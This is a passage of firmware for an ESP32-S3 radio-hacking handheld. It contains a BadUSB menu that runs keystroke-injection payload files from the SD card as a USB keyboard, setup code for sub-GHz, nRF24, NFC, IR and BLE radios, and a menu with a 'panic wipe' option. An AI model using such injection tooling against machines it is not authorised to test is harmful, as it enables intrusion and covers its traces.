        if (dir){ for(File f=dir.openNextFile(); f && nn<40; f=dir.openNextFile()){ if(!f.isDirectory()){ String nm=f.name(); int sl=nm.lastIndexOf('/'); names[nn++]= sl>=0?nm.substring(sl+1):nm; } f.close(); } dir.close(); }
        if (nn==0){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("no /badusb/*.txt on SD", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); ledsAll(0); delay(1400); lp=encoder.getPosition(); continue; }
        int s2=0; long lp2=encoder.getPosition(); bool run=false;
        while (true){ readEncoder(); long p2=encoder.getPosition(); int d2=p2-lp2; lp2=p2; if(d2) s2=(s2+(d2>0?1:nn-1))%nn;
          canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM); canvas.setTextColor(theme.accent); canvas.drawString("pick payload",4,2);
          int top=s2<9?0:s2-8, yy=16; for(int i=top;i<nn&&yy<SCR_H-13;i++){ if(i==s2)canvas.fillRect(2,yy-1,SCR_W-4,13,theme.accent); canvas.setTextColor(i==s2?TFT_BLACK:theme.text); canvas.drawString((i==s2?">":" ")+names[i].substring(0,26),4,yy); yy+=13; }
          canvas.setTextColor(theme.text); canvas.drawString("click=run back=cancel",4,SCR_H-11); canvas.pushSprite(0,0); readEncoder();
          if(selPressed()){run=true;break;} if(backPressed())break; delay(12); }
        if (run) { delay(400); duckyRunFile("/badusb/"+names[s2]); }
      }
      ledsAll(0);
      canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_GREEN); canvas.setTextDatum(MC_DATUM); canvas.drawString("payload sent", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
      logCapture("badusb","payload sent"); delay(1200);
      lp=encoder.getPosition();
    }
    if (backPressed()) break;
  }
#endif
}

// ===========================================================================
//  SETUP
// ===========================================================================
void setup() {
  // 1) LATCH POWER FIRST — or the board shuts off on battery
  pinMode(PIN_PWR_EN, OUTPUT); digitalWrite(PIN_PWR_EN, HIGH);

  pinMode(PIN_USER_KEY, INPUT_PULLUP);
  pinMode(PIN_ENC_KEY,  INPUT_PULLUP);
  pinMode(PIN_CC_CS,  OUTPUT); pinMode(PIN_NRF_CS, OUTPUT);
  pinMode(PIN_SD_CS,  OUTPUT); pinMode(PIN_TFT_CS, OUTPUT);
  spiIdleAll();

  Serial.begin(115200);

  // radar colors (Cardputer Zero spec): WiFi green, BLE blue, subGHz amber,
  // NFC purple, trackers red
  layerCol[L_WIFI]  = TFT_GREEN;
  layerCol[L_BLE]   = TFT_BLUE;
  layerCol[L_SUBG]  = TFT_ORANGE;      // amber
  layerCol[L_NRF]   = TFT_MAGENTA;     // 2.4GHz nRF
  layerCol[L_NFC]   = TFT_PURPLE;
  layerCol[L_TRACK] = TFT_RED;

  loadTheme();

  // display + buffer
  pinMode(PIN_TFT_BL, OUTPUT); digitalWrite(PIN_TFT_BL, HIGH);
  tft.init(); tft.setRotation(3);     // landscape 320x170 (flipped to match board orientation)
  void* sp = canvas.createSprite(SCR_W, SCR_H);   // full-screen buffer
  if (!sp) { tft.fillScreen(TFT_BLACK); tft.setTextColor(TFT_WHITE);
             tft.setTextDatum(MC_DATUM); tft.drawString("SPRITE ALLOC FAIL", SCR_W/2, SCR_H/2); delay(3000); }

  leds.begin(); leds.setBrightness(40); ledsAll(0);

  // radios + SD share the display's SPI bus (one bus, CS-arbitrated)
  gbus = &tft.getSPIinstance();

  // peripherals
  initCC1101();
  initNrf();
  initNfc();
  initIr();
  initSd();
  initI2S();
  if (sdReady) { SD.mkdir("/captures"); SD.mkdir("/badusb"); }

#if ARDUINO_USB_MODE == 0
  USB.begin(); Keyboard.begin();                 // HID keyboard for BadUSB
#endif

  NimBLEDevice::init("");

  drawSplash();
  beep(1500, 70); delay(45); beep(2300, 70);   // boot chirp = proof audio is alive
  delay(1600);
  screen = SCR_HOME;
}

// ===========================================================================
//  LOOP  — state machine
// ===========================================================================
void loop() {
  readEncoder();
  long pos = encoder.getPosition();
  int delta = pos - lastEncPos; lastEncPos = pos;

  if (screen == SCR_HOME) {
    if (delta) { wheelIdx = (wheelIdx + delta % WHEEL_N + WHEEL_N) % WHEEL_N; drawHome(); }
    else drawHome();
    if (selPressed()) {
      screen = wheel[wheelIdx].go;
      switch (screen) {
        case SCR_WIFI: runWifi(); break;
        case SCR_BLE:  runBle();  break;
        case SCR_RADAR: runRadar(); break;
        case SCR_SUBGHZ: runSubGhz(); break;
        case SCR_NRF:  runNrf();  break;
        case SCR_NFC:  runNfc();  break;
        case SCR_IR:   runIr();   break;
        case SCR_CAPTURES: runCaptureBrowser(); break;
        case SCR_BADUSB: runBadUsb(); break;
        case SCR_WEBUI: runWebUI(); break;
        case SCR_FILES: runFileManager(); break;
        case SCR_PROWL: runProwl(); break;
        case SCR_SETTINGS: setIdx = 0; drawSettings(); break;
        default: break;
      }
    }
    delay(20);
    return;
  }

  if (screen == SCR_SETTINGS) {
    if (delta) { setIdx = (setIdx + delta % SET_N + SET_N) % SET_N; drawSettings(); }
    if (selPressed()) {
      switch (setIdx) {
        case 0: accentP = (accentP + 1) % 6; theme.accent = accentPalette[accentP];
                theme.hi = theme.accent; saveTheme(); drawSettings(); break;
        case 1: homeStyle ^= 1; saveTheme(); drawSettings(); break;   // wheel <-> grid
        case 2: wifiConnect(); break;                  // join a network (also NTP-syncs the clock)
        case 3: setClockManual(); break;
        case 4: screen = SCR_SELFTEST; runSelfTest(); break;
        case 5: rebootDevice(); break;
        case 6: powerOff(); break;
        case 7: panicWipe(); break;   // flames anim + wipe + reboot
      }
    }
    if (backPressed()) screen = SCR_HOME;
    delay(20);
    return;
  }

  // one-shot tool screens: wait for back/click to return home
  if (backPressed() || selPressed()) { screen = SCR_HOME; drawHome(); }
  delay(30);
}

/* ============================================================================
 *  TFT_eSPI  SETUP  (put this in your User_Setup.h, or a User_Setup_Select
 *  custom file — the sketch's pin #defines above do NOT configure TFT_eSPI):
 *
 *    #define ST7789_DRIVER
 *    #define TFT_WIDTH  170
 *    #define TFT_HEIGHT 320
 *    #define TFT_MOSI 9
 *    #define TFT_SCLK 11
 *    #define TFT_CS   41
 *    #define TFT_DC   16
 *    #define TFT_RST  40     // try -1 if blank/garbled
 *    #define TFT_BL   21
 *    #define TFT_BACKLIGHT_ON HIGH
 *    #define LOAD_GLCD
 *    #define LOAD_GFXFF
 *    #define SMOOTH_FONT
 *    #define SPI_FREQUENCY 40000000
 *
 *  Board in Arduino IDE:  "ESP32S3 Dev Module", PSRAM: "OPI PSRAM",
 *  Flash 16MB, USB CDC On Boot: Enabled.
 *
 *  Libraries: TFT_eSPI, mathertel/RotaryEncoder, Adafruit NeoPixel,
 *  RadioLib(6.5.0), RF24, Adafruit PN532, IRremoteESP8266, NimBLE-Arduino.
 * ==========================================================================*/
